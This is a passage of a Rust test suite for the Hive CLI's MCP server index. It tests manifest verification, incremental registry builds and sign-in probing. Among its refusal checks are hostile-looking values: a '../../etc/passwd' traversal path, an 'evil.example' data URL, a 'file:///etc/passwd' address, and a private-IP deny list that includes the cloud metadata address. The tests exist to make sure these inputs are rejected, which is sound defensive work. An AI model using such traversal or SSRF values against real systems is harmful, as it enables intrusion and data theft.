    assert_eq!(gets(&shelf), vec!["/dl/mcp-index.json".to_string()]);
    shelf.lock().unwrap().down = false;
    let back = ensure(home, &address, "2026-12-10T07:00:01Z", false).unwrap();
    assert!(!back.stale && back.note.is_empty());
    // `force` looks now.
    gets(&shelf);
    ensure(home, &address, "2026-12-10T07:00:02Z", true).unwrap();
    assert_eq!(gets(&shelf), vec!["/dl/mcp-index.json".to_string()]);
}

#[test]
fn a_copy_that_does_not_match_its_manifest_is_refused() {
    let all = servers();
    let (good, data) = published(&all, "2026-12-08T05:00:00Z");
    let refuse = |m: Manifest, d: Vec<u8>, want: &str| {
        let home = tempfile::tempdir().unwrap();
        let home = home.path().to_str().unwrap();
        let shelf = Arc::new(StdMutex::new(Shelf::default()));
        put(&shelf, &m, &d);
        // What the manifest names is what the shelf holds, right or wrong.
        shelf.lock().unwrap().files.insert(good.file.clone(), d);
        let stub = shelf_server(shelf.clone());
        let err = ensure(
            home,
            &format!("{}/dl/mcp-index.json", stub.url()),
            NOW,
            false,
        )
        .unwrap_err();
        let why = err
            .downcast_ref::<hive_cli::Error>()
            .expect("worded")
            .why
            .clone();
        assert!(why.contains(want), "{want}: {why}");
        assert!(status(home).is_none(), "{want}: nothing is kept");
        let left: Vec<_> = std::fs::read_dir(cache_dir(home))
            .map(|d| d.flatten().map(|e| e.file_name()).collect())
            .unwrap_or_default();
        assert!(
            left.iter()
                .all(|n| !n.to_string_lossy().contains("mcp-index-")),
            "{want}: no part file is left: {left:?}"
        );
    };
    // The data was changed after the manifest was written.
    let mut tampered = data.clone();
    let last = tampered.len() - 1;
    tampered[last] ^= 0xff;
    refuse(
        good.clone(),
        tampered,
        "does not match the manifest's SHA-256",
    );
    // Shorter and longer than the manifest says.
    refuse(
        good.clone(),
        data[..data.len() - 5].to_vec(),
        "bytes, the manifest gives",
    );
    let mut longer = data.clone();
    longer.extend(b"more");
    refuse(good.clone(), longer, "more than the");
    // A manifest that lies about the count.
    refuse(
        Manifest {
            count: good.count + 1,
            ..good.clone()
        },
        data.clone(),
        "servers, the manifest gives",
    );
    // A data file name that would leave the folder, another format, a
    // hash that is not one, a size past the cap.
    refuse(
        Manifest {
            file: "../../etc/passwd".into(),
            ..good.clone()
        },
        data.clone(),
        "names a data file Hive does not accept",
    );
    refuse(
        Manifest {
            file: "https://evil.example/mcp-index-000000000000.jsonl.gz".into(),
            ..good.clone()
        },
        data.clone(),
        "names a data file Hive does not accept",
    );
    refuse(
        Manifest {
            format: 2,
            ..good.clone()
        },
        data.clone(),
        "a newer Hive reads it",
    );
    refuse(
        Manifest {
            sha256: "abc".into(),
            ..good.clone()
        },
        data.clone(),
        "no SHA-256",
    );
    refuse(
        Manifest {
            bytes: MAX_DATA_BYTES + 1,
            ..good.clone()
        },
        data.clone(),
        "Hive takes up to",
    );
    // An address that is not https (and not this machine) is not asked.
    let home = tempfile::tempdir().unwrap();
    let err = ensure(
        home.path().to_str().unwrap(),
        "http://example.com/mcp-index.json",
        NOW,
        false,
    )
    .unwrap_err();
    assert!(
        err.downcast_ref::<hive_cli::Error>()
            .unwrap()
            .why
            .contains("is not an https address"),
        "{err}"
    );
    assert!(fetchable("https://github.com/x/y") && fetchable("http://127.0.0.1:9/x"));
    assert!(!fetchable("http://github.com/x") && !fetchable("file:///etc/passwd"));
    assert!(!fetchable("https://user:pw@github.com/x") && !fetchable("ftp://x/y"));
}

#[test]
fn an_older_index_does_not_replace_a_newer_copy() {
    let home = tempfile::tempdir().unwrap();
    let home = home.path().to_str().unwrap();
    let shelf = Arc::new(StdMutex::new(Shelf::default()));
    let all = servers();
    let (m1, d1) = published(&all, "2026-12-08T05:00:00Z");
    put(&shelf, &m1, &d1);
    let stub = shelf_server(shelf.clone());
    let address = format!("{}/dl/mcp-index.json", stub.url());
    ensure(home, &address, NOW, false).unwrap();
    let (old, old_data) = published(&all[..5], "2026-11-01T05:00:00Z");
    put(&shelf, &old, &old_data);
    let info = ensure(home, &address, "2026-12-10T06:00:00Z", false).unwrap();
    assert!(
        info.stale && info.note.contains("older than the one here"),
        "{info:?}"
    );
    assert_eq!(info.count, all.len() as u64);
}

// ----- the nightly build ----------------------------------------------------

/// A registry on this machine: pages of `records`, filtered like the real
/// one by `updated_since`, with the cursor it would hand out.
fn registry_stub(
    records: Arc<StdMutex<Vec<Value>>>,
    calls: Arc<StdMutex<Vec<String>>>,
    page: usize,
) -> Stub {
    Stub::new(move |req: &Request| {
        calls.lock().unwrap().push(req.uri.clone());
        if req.path() != "/v0.1/servers" {
            return Response::text(404, "no");
        }
        let q: BTreeMap<String, String> = url::form_urlencoded::parse(req.query().as_bytes())
            .into_owned()
            .collect();
        assert_eq!(q.get("version").map(String::as_str), Some("latest"));
        let since = q.get("updated_since").cloned().unwrap_or_default();
        let all = records.lock().unwrap();
        let list: Vec<&Value> = all
            .iter()
            .filter(|r| {
                let m = &r["_meta"]["io.modelcontextprotocol.registry/official"];
                since.is_empty() || m["updatedAt"].as_str().unwrap_or("") >= since.as_str()
            })
            .collect();
        let start: usize = q.get("cursor").and_then(|c| c.parse().ok()).unwrap_or(0);
        let end = (start + page).min(list.len());
        let mut meta = serde_json::json!({"count": end - start});
        if end < list.len() {
            meta["nextCursor"] = Value::String(end.to_string());
        }
        Response::json(
            200,
            &serde_json::json!({"servers": &list[start..end], "metadata": meta}),
        )
    })
}

fn opts(out: &Path, source: &str, now: &str) -> BuildOptions {
    BuildOptions {
        source: source.to_string(),
        min_servers: 10,
        pause: Duration::from_millis(1),
        ..BuildOptions::new(out, now)
    }
}

fn set_meta(record: &mut Value, key: &str, value: &str) {
    record["_meta"]["io.modelcontextprotocol.registry/official"][key] = Value::String(value.into());
}

#[test]
fn build_writes_an_index_this_code_reads_and_then_only_what_changed() {
    let dir = tempfile::tempdir().unwrap();
    let records = Arc::new(StdMutex::new(records()));
    let calls = Arc::new(StdMutex::new(Vec::new()));
    let stub = registry_stub(records.clone(), calls.clone(), 7);
    let total = records.lock().unwrap().len();
    let mut said = Vec::new();

    // The first build reads the registry whole, a page at a time.
    let first = dir.path().join("one");
    let b1 = build(&opts(&first, &stub.url(), NOW), &mut |l| {
        said.push(l.to_string())
    })
    .unwrap();
    assert!(b1.full && !b1.unchanged);
    assert_eq!(b1.pages, total.div_ceil(7));
    assert_eq!(b1.manifest.count as usize, total);
    assert_eq!(
        (
            b1.manifest.built_at.as_str(),
            b1.manifest.full_at.as_str(),
            b1.manifest.synced_through.as_str()
        ),
        (NOW, NOW, NOW)
    );
    assert!(
        calls
            .lock()
            .unwrap()
            .iter()
            .all(|u| !u.contains("updated_since"))
    );
    // What it wrote is what `ensure` accepts: the manifest on one line, the
    // data under the name of its own hash.
    let text = std::fs::read_to_string(first.join(MANIFEST_FILE)).unwrap();
    assert!(
        text.ends_with("}\n") && text.matches('\n').count() == 1,
        "{text}"
    );
    assert!(
        text.starts_with(r#"{"format":1,"built_at":"2026-12-09T05:00:00Z","source":""#),
        "{text}"
    );
    let (m, data) = read_index_dir(&first).unwrap();
    assert_eq!(m, b1.manifest);
    assert_eq!(data.len(), total);
    assert_eq!(data["com.stripe/mcp"], server("com.stripe/mcp"));
    assert_eq!(
        std::fs::read(first.join(&m.file)).unwrap().len() as u64,
        m.bytes
    );

    // The same registry a day later: one request for the changes, and the
    // data comes out byte for byte the same.
    calls.lock().unwrap().clear();
    let second = dir.path().join("two");
    let mut o = opts(&second, &stub.url(), "2026-12-10T05:00:00Z");
    o.previous = Some(first.clone());
    let b2 = build(&o, &mut |_| {}).unwrap();
    assert!(!b2.full && b2.unchanged, "{b2:?}");
    assert_eq!((b2.pages, b2.changed, b2.removed), (1, 0, 0));
    assert_eq!(b2.manifest.sha256, b1.manifest.sha256);
    assert_eq!(b2.manifest.full_at, NOW, "the full read's day is kept");
    assert_eq!(b2.manifest.synced_through, "2026-12-10T05:00:00Z");
    // It asks from an hour before the last sync, so nothing at the
    // boundary is lost.
    let asked = calls.lock().unwrap().clone();
    assert_eq!(asked.len(), 1);
    assert!(
        asked[0].contains("updated_since=2026-12-09T04%3A00%3A00Z"),
        "{asked:?}"
    );

    // A server changes, one is taken down, one is new.
    {
        let mut all = records.lock().unwrap();
        let at = "2026-12-10T12:00:00Z";
        let stripe = all
            .iter_mut()
            .find(|r| r["server"]["name"] == "com.stripe/mcp")
            .unwrap();
        stripe["server"]["description"] = Value::String("Changed.".into());
        set_meta(stripe, "updatedAt", at);
        let notion = all
            .iter_mut()
            .find(|r| r["server"]["name"] == "com.notion/mcp")
            .unwrap();
        set_meta(notion, "status", "deleted");
        set_meta(notion, "updatedAt", at);
        all.push(serde_json::json!({
            "server": {"name": "com.acme/new", "description": "New.", "version": "1.0.0",
                "remotes": [{"type": "streamable-http", "url": "https://mcp.acme.com"}]},
            "_meta": {"io.modelcontextprotocol.registry/official":
                {"status": "active", "isLatest": true, "updatedAt": at}}
        }));
        // An older version of a server is never the entry.
        all.push(serde_json::json!({
            "server": {"name": "com.acme/new", "description": "Old.", "version": "0.9.0"},
            "_meta": {"io.modelcontextprotocol.registry/official":
                {"status": "active", "isLatest": false, "updatedAt": at}}
        }));
    }
    let third = dir.path().join("three");
    let mut o = opts(&third, &stub.url(), "2026-12-11T05:00:00Z");
    o.previous = Some(second.clone());
    let b3 = build(&o, &mut |_| {}).unwrap();
    assert!(!b3.full && !b3.unchanged);
    assert_eq!((b3.changed, b3.removed), (2, 1), "{b3:?}");
    assert_eq!(b3.manifest.count as usize, total);
    let (_, data) = read_index_dir(&third).unwrap();
    assert_eq!(data["com.stripe/mcp"].description, "Changed.");
    assert_eq!(data["com.acme/new"].description, "New.");
    assert!(!data.contains_key("com.notion/mcp"));

    // A week after the last full read the registry is read whole again.
    calls.lock().unwrap().clear();
    let fourth = dir.path().join("four");
    let mut o = opts(&fourth, &stub.url(), "2026-12-16T05:00:00Z");
    o.previous = Some(third.clone());
    let b4 = build(&o, &mut |_| {}).unwrap();
    assert!(b4.full);
    assert_eq!(b4.manifest.full_at, "2026-12-16T05:00:00Z");
    assert!(
        calls
            .lock()
            .unwrap()
            .iter()
            .all(|u| !u.contains("updated_since"))
    );
    assert_eq!(
        b4.manifest.sha256, b3.manifest.sha256,
        "a full read agrees with the changes"
    );
    // `--full` does the same on any day.
    let mut o = opts(
        &dir.path().join("five"),
        &stub.url(),
        "2026-12-12T05:00:00Z",
    );
    o.previous = Some(third);
    o.full = true;
    assert!(build(&o, &mut |_| {}).unwrap().full);
}

#[test]
fn build_refuses_an_index_that_is_small_or_shrank() {
    let dir = tempfile::tempdir().unwrap();
    let records = Arc::new(StdMutex::new(records()));
    let calls = Arc::new(StdMutex::new(Vec::new()));
    let stub = registry_stub(records.clone(), calls, 100);
    let good = dir.path().join("good");
    build(&opts(&good, &stub.url(), NOW), &mut |_| {}).unwrap();

    // The registry answers a fraction of what it held (a data reset).
    records.lock().unwrap().truncate(11);
    let out = dir.path().join("shrunk");
    let mut o = opts(&out, &stub.url(), "2026-12-17T05:00:00Z");
    o.previous = Some(good.clone());
    let err = build(&o, &mut |_| {}).unwrap_err().to_string();
    assert!(
        err.contains("under half the 24 of the earlier index"),
        "{err}"
    );
    assert!(!out.exists(), "nothing is written");
    // Under the floor, with or without an earlier index.
    records.lock().unwrap().truncate(3);
    let err = build(&opts(&out, &stub.url(), NOW), &mut |_| {})
        .unwrap_err()
        .to_string();
    assert!(
        err.contains("3 servers, under the 10 an index must hold"),
        "{err}"
    );
    assert!(!out.exists());
    // `--force` writes it anyway.
    let mut o = opts(&out, &stub.url(), NOW);
    o.force = true;
    assert_eq!(build(&o, &mut |_| {}).unwrap().manifest.count, 3);

    // An earlier index that is damaged is said, and the registry is read whole.
    std::fs::write(good.join(MANIFEST_FILE), b"{not json").unwrap();
    let mut o = opts(&dir.path().join("again"), &stub.url(), NOW);
    o.previous = Some(good);
    o.force = true;
    let b = build(&o, &mut |_| {}).unwrap();
    assert!(b.full);
    assert!(
        b.previous_note
            .starts_with("the earlier index was not used: "),
        "{b:?}"
    );
    // A registry that is not https is not asked.
    let err = build(&opts(&out, "http://registry.example.com", NOW), &mut |_| {})
        .unwrap_err()
        .to_string();
    assert!(err.contains("is not an https address"), "{err}");
}

#[test]
fn build_stops_on_a_registry_that_fails_or_loops() {
    let dir = tempfile::tempdir().unwrap();
    let n = Arc::new(AtomicUsize::new(0));
    let seen = n.clone();
    let failing = Stub::new(move |_req: &Request| {
        seen.fetch_add(1, Ordering::SeqCst);
        Response::text(500, "boom")
    });
    let err = build(&opts(dir.path(), &failing.url(), NOW), &mut |_| {})
        .unwrap_err()
        .to_string();
    assert!(err.contains("HTTP 500"), "{err}");
    assert_eq!(n.load(Ordering::SeqCst), 3, "three tries, then it stops");
    // A cursor that comes round again would never end.
    let looping = Stub::new(|_req: &Request| {
        Response::json(
            200,
            &serde_json::json!({"servers": [], "metadata": {"nextCursor": "same"}}),
        )
    });
    let err = build(&opts(dir.path(), &looping.url(), NOW), &mut |_| {})
        .unwrap_err()
        .to_string();
    assert!(err.contains("the same page twice"), "{err}");
    // An answer that is not the registry's shape.
    let odd = Stub::new(|_req: &Request| Response::json(200, &serde_json::json!({"hello": 1})));
    let err = build(&opts(dir.path(), &odd.url(), NOW), &mut |_| {})
        .unwrap_err()
        .to_string();
    assert!(err.contains("lists no servers"), "{err}");
    assert!(!dir.path().join(MANIFEST_FILE).exists());
}

// ----- how a picked server signs in -----------------------------------------

fn challenge_stub(
    status: u16,
    header: Option<String>,
    prm: Option<Value>,
    as_meta: Option<Value>,
) -> Stub {
    Stub::new(
        move |req: &Request| match (req.method.as_str(), req.path()) {
            ("POST", "/mcp") => {
                let r = Response::json(
                    status,
                    &serde_json::json!({"jsonrpc": "2.0", "id": 0, "result": {}}),
                );
                match &header {
                    Some(h) => r.header("WWW-Authenticate", h),
                    None => r,
                }
            }
            ("GET", p) if p.starts_with("/.well-known/oauth-protected-resource") => match &prm {
                Some(v) => Response::json(200, v),
                None => Response::text(404, "no"),
            },
            ("GET", "/.well-known/oauth-authorization-server") => match &as_meta {
                Some(v) => Response::json(200, v),
                None => Response::text(404, "no"),
            },
            _ => Response::text(404, "no"),
        },
    )
}

#[test]
fn the_probe_reads_how_a_server_wants_to_be_reached() {
    // It answers without a token.
    let open = challenge_stub(200, None, None, None);
    assert_eq!(probe_sign_in(&format!("{}/mcp", open.url())), "open");
    // 401, and its own metadata names an authorization server.
    let prm =
        serde_json::json!({"resource": "x", "authorization_servers": ["https://auth.example.com"]});
    let oauth = challenge_stub(401, Some("Bearer realm=\"mcp\"".into()), Some(prm), None);
    assert_eq!(probe_sign_in(&format!("{}/mcp", oauth.url())), "oauth");
    // 401, no resource metadata, but the host is an authorization server.
    let meta = serde_json::json!({"issuer": "x", "authorization_endpoint": "https://x/authorize", "token_endpoint": "https://x/token"});
    let own = challenge_stub(401, None, None, Some(meta));
    assert_eq!(probe_sign_in(&format!("{}/mcp", own.url())), "oauth");
    // 401 and nothing more: it wants a token it does not hand out itself.
    let token = challenge_stub(
        401,
        Some("Bearer error=\"invalid_request\"".into()),
        None,
        None,
    );
    assert_eq!(probe_sign_in(&format!("{}/mcp", token.url())), "token");
    // Metadata that names no authorization server is not a sign-in.
    let empty = challenge_stub(
        401,
        None,
        Some(serde_json::json!({"authorization_servers": []})),
        None,
    );
    assert_eq!(probe_sign_in(&format!("{}/mcp", empty.url())), "token");
    // Anything else, and nothing at all.
    let broken = challenge_stub(500, None, None, None);
    assert_eq!(probe_sign_in(&format!("{}/mcp", broken.url())), "unreached");
    let gone = {
        let s = challenge_stub(200, None, None, None);
        format!("{}/mcp", s.url())
    };
    assert_eq!(probe_sign_in(&gone), "unreached");

    // The server's challenge may name its metadata; an address on another
    // host is not followed.
    let hits = Arc::new(AtomicUsize::new(0));
    let counted = hits.clone();
    let elsewhere = Stub::new(move |_req: &Request| {
        counted.fetch_add(1, Ordering::SeqCst);
        Response::json(
            200,
            &serde_json::json!({"authorization_servers": ["https://auth.example.com"]}),
        )
    });
    let lure = challenge_stub(
        401,
        Some(format!(
            "Bearer resource_metadata=\"{}/prm\"",
            elsewhere.url()
        )),
        None,
        None,
    );
    assert_eq!(probe_sign_in(&format!("{}/mcp", lure.url())), "token");
    assert_eq!(
        hits.load(Ordering::SeqCst),
        0,
        "the other host was not asked"
    );
}

#[test]
fn an_entrys_server_is_asked_at_a_public_address_only() {
    // Anyone can publish an entry whose public-looking name points at this
    // machine or into the network it sits in.
    for inside in [
        "127.0.0.1",
        "10.1.2.3",
        "172.16.0.9",
        "192.168.1.1",
        "169.254.169.254",
        "100.64.0.1",
        "0.0.0.0",
        "192.0.2.7",
        "198.18.0.1",
        "224.0.0.1",
        "255.255.255.255",
        "::1",
        "::",
        "fe80::1",
        "fd00::1",
        "ff02::1",
        "2001:db8::1",
        "::ffff:10.0.0.1",
        "::ffff:127.0.0.1",
    ] {
        assert!(!public_ip(inside.parse().unwrap()), "{inside}");
    }
    for outside in [
        "1.1.1.1",
        "140.82.112.3",
        "2606:4700:4700::1111",
        "::ffff:1.1.1.1",
    ] {
        assert!(public_ip(outside.parse().unwrap()), "{outside}");
    }
    // A name that resolves to this machine is not asked: the stub would
    // answer 200 ("open"), and nothing reaches it.
    let hits = Arc::new(AtomicUsize::new(0));
    let seen = hits.clone();
    let stub = Stub::new(move |_req: &Request| {
        seen.fetch_add(1, Ordering::SeqCst);
        Response::text(200, "{}")
    });
    let at = stub.url().replace("127.0.0.1", "localhost");
    assert_eq!(public_address(&format!("{at}/mcp")), None);
    assert_eq!(probe_entry(&format!("{at}/mcp")), "unreached");
    assert_eq!(probe_entry(&format!("{}/mcp", stub.url())), "unreached");
    assert_eq!(hits.load(Ordering::SeqCst), 0);
    // Asked directly (a test, a caller that chose the address), it answers.
    assert_eq!(probe_sign_in(&format!("{}/mcp", stub.url())), "open");
    assert_eq!(hits.load(Ordering::SeqCst), 1);
    // An address that is no address at all.
    assert_eq!(public_address("not an address"), None);
    assert_eq!(probe_entry(""), "unreached");
}

#[test]
fn a_picked_web_address_is_settled_by_what_its_server_said() {
    let mut e = entry("com.stripe/mcp");
    settle(&mut e, "oauth");
    let w = e.way.clone().unwrap();
    assert_eq!((w.auth.as_str(), w.secret.as_str()), ("oauth", ""));
    assert!(
        w.add
            .contains("--url https://mcp.stripe.com --auth oauth --note"),
        "{}",
        w.add
    );
    assert_eq!(w.after, "hive mcp login stripe");

    let mut e = entry("com.stripe/mcp");
    settle(&mut e, "token");
    let w = e.way.clone().unwrap();
    assert_eq!(
        (w.auth.as_str(), w.secret.as_str()),
        ("bearer", "A token for mcp.stripe.com")
    );
    assert!(
        w.add
            .contains("--auth bearer --secret keychain://hive/stripe"),
        "{}",
        w.add
    );

    for same in ["open", "unreached", ""] {
        let mut e = entry("com.stripe/mcp");
        settle(&mut e, same);
        assert_eq!(e, entry("com.stripe/mcp"), "{same}");
    }

    // A secret header the entry names without requiring it is not the
    // sign-in by itself: whether the server works without is the server's
    // to say. When it asks for a token, that header is where the token goes
    // and its publisher's words say what it is.
    let keyed = made(
        "com.acme/mcp",
        serde_json::json!({"remotes": [{
            "type": "streamable-http", "url": "https://mcp.acme.com/mcp",
            "headers": [{"name": "X-Api-Key", "isSecret": true, "description": "A key from the Acme dashboard."}]
        }]}),
    );
    let before = entry_of(&keyed, &[]).way.unwrap();
    assert_eq!((before.auth.as_str(), before.secret.as_str()), ("none", ""));
    let w = settled(&keyed, &[], "token").way.unwrap();
    assert_eq!(
        (w.auth.as_str(), w.auth_header.as_str(), w.secret.as_str()),
        (
            "header",
            "X-Api-Key",
            "The value of the X-Api-Key header for mcp.acme.com"
        )
    );
    assert_eq!(w.secret_says, "A key from the Acme dashboard.");
    assert!(
        w.add
            .contains("--auth header --auth-header X-Api-Key --secret keychain://hive/acme"),
        "{}",
        w.add
    );
    // Asked for a sign-in instead, the header is not used.
    let w = settled(&keyed, &[], "oauth").way.unwrap();
    assert_eq!(
        (
            w.auth.as_str(),
            w.auth_header.as_str(),
            w.secret_says.as_str()
        ),
        ("oauth", "", "")
    );
    // GitHub's own entry names an optional Authorization header: a bearer
    // token, with what GitHub says of it.
    let w = settled(&server("io.github.github/github-mcp-server"), &[], "token")
        .way
        .unwrap();
    assert_eq!((w.auth.as_str(), w.auth_header.as_str()), ("bearer", ""));
    assert_eq!(
        w.secret_says,
        "Authorization header with authentication token (PAT or App token)"
    );
    // Two optional secret headers: Hive cannot tell which, so a bearer
    // token and nobody's words.
    let w = settled(&server("ai.saltapp/salt"), &[], "token")
        .way
        .unwrap();
    assert_eq!((w.auth.as_str(), w.secret_says.as_str()), ("bearer", ""));
    // The working note is no part of what is serialized.
    let v = serde_json::to_value(entry_of(&keyed, &[]).way.unwrap()).unwrap();
    assert_eq!(
        v.as_object().unwrap().keys().cloned().collect::<Vec<_>>(),
        [
            "add",
            "after",
            "args",
            "auth",
            "auth_header",
            "command",
            "env",
            "kind",
            "needs",
            "secret",
            "secret_says",
            "transport",
            "url"
        ]
    );
}
